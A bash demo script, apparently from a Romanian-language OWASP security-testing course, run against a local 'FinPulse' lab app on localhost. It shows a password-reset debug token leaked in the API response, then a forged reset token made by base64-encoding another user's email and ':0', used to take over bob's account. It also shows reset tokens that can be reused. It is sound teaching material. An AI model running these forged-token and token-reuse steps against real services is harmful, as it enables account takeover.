#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 3 · Resetarea parolei: token în răspuns, previzibil, reutilizabil
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
type b64url >/dev/null 2>&1 || b64url() { printf '%s' "$1" | base64 | tr -d '\n=' | tr '+/' '-_'; }
# jwt_part <jwt> <1|2> → decodes the header (1) or the payload (2) locally (never paste tokens into online decoders)
jwt_part() { local s; s=$(printf '%s' "$1" | cut -d. -f"$2" | tr '_-' '/+'); while [ $(( ${#s} % 4 )) -ne 0 ]; do s="$s="; done; printf '%s' "$s" | base64 -d; echo; }
# hs256 <data> <secret> → base64url HMAC-SHA256 signature (openssl)
hs256() { printf '%s' "$1" | openssl dgst -sha256 -hmac "$2" -binary | base64 | tr -d '=\n' | tr '+/' '-_'; }
# short → shortens JWTs in the output (eyJhbGciOi…)
short() { sed -E 's/(eyJ[A-Za-z0-9_-]{6})[A-Za-z0-9_.-]*/\1…/g'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'curl -s -w "\nHTTP %{http_code}\n" -X POST "$BASE/api/v1/auth/forgot" -H '\''Content-Type: application/json'\'' -d '\''{"email":"alice@alpha.finpulse.test"}'\'''
step 'curl -s -w "\nHTTP %{http_code}\n" -X POST "$BASE/api/v1/auth/forgot" -H '\''Content-Type: application/json'\'' -d '\''{"email":"nobody@alpha.finpulse.test"}'\'''
step 'DEBUG=$(curl -s -X POST "$BASE/api/v1/auth/forgot" -H '\''Content-Type: application/json'\'' -d '\''{"email":"alice@alpha.finpulse.test"}'\'' | sed -n '\''s/.*"debugToken":"\([^"]*\)".*/\1/p'\''); echo "debugToken=$DEBUG"; printf '\''%s'\'' "$DEBUG" | base64 -d; echo'
step 'FORGED=$(printf '\''bob@beta.finpulse.test:0'\'' | base64); echo "$FORGED"'
step 'curl -s -w "\nHTTP %{http_code}\n" -X POST "$BASE/api/v1/auth/reset" -H '\''Content-Type: application/json'\'' -d "{\"token\":\"$FORGED\",\"newPassword\":\"Hacked-in-QA-lab-1\"}"'
step 'curl -s -o /dev/null -w "login bob with the new password -> %{http_code}\n" -X POST "$BASE/api/v1/auth/login" -H '\''Content-Type: application/json'\'' -d '\''{"email":"bob@beta.finpulse.test","password":"Hacked-in-QA-lab-1"}'\'''
step 'for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST "$BASE/api/v1/auth/reset" -H '\''Content-Type: application/json'\'' -d "{\"token\":\"$DEBUG\",\"newPassword\":\"Alpha#2026-Reuse-0$n\"}"; done'
step 'curl -s "$BASE/__lab/mailbox?to=alice@alpha.finpulse.test" | sed -E '\''s/([0-9a-f]{8})[0-9a-f]{56}/\1…/g'\''; echo'
step 'RT1=$(curl -s "$BASE/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o '\''"token":"[0-9a-f]\{64\}"'\'' | head -n 1 | cut -d'\''"'\'' -f4); RT2=$(curl -s "$BASE/__lab/mailbox?to=alice@alpha.finpulse.test" | grep -o '\''"token":"[0-9a-f]\{64\}"'\'' | tail -n 1 | cut -d'\''"'\'' -f4); echo "RT1=${RT1:0:8}… RT2=${RT2:0:8}…"'
step 'for n in 1 2; do curl -s -w " -> HTTP %{http_code}\n" -X POST "$BASE/api/v1/auth/reset" -H '\''Content-Type: application/json'\'' -d "{\"token\":\"$RT2\",\"newPassword\":\"Alpha#2026-Reset-0$n\"}"; done'
step 'curl -s -w " -> HTTP %{http_code}\n" -X POST "$BASE/api/v1/auth/reset" -H '\''Content-Type: application/json'\'' -d "{\"token\":\"$RT1\",\"newPassword\":\"Alpha#2026-Reset-03\"}"'
